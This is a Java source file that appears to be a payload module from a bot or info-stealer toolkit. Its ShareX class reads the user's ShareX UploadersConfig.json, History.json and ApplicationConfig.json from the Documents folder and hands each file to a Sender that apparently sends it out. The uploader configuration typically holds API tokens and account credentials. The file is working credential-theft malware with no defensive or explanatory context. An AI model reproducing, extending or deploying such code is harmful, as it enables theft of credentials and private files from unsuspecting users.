package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.FileUtil;

public final class ShareX implements Payload
{
    @Override
    public void execute() throws Exception
    {
        FileUtil.getFile(System.getProperty("user.home") + "\\Documents\\ShareX\\" + "UploadersConfig.json").ifPresent(Sender::send);
        FileUtil.getFile(System.getProperty("user.home") + "\\Documents\\ShareX\\" + "History.json").ifPresent(Sender::send);
        FileUtil.getFile(System.getProperty("user.home") + "\\Documents\\ShareX\\" + "ApplicationConfig.json").ifPresent(Sender ::send);
    }
}
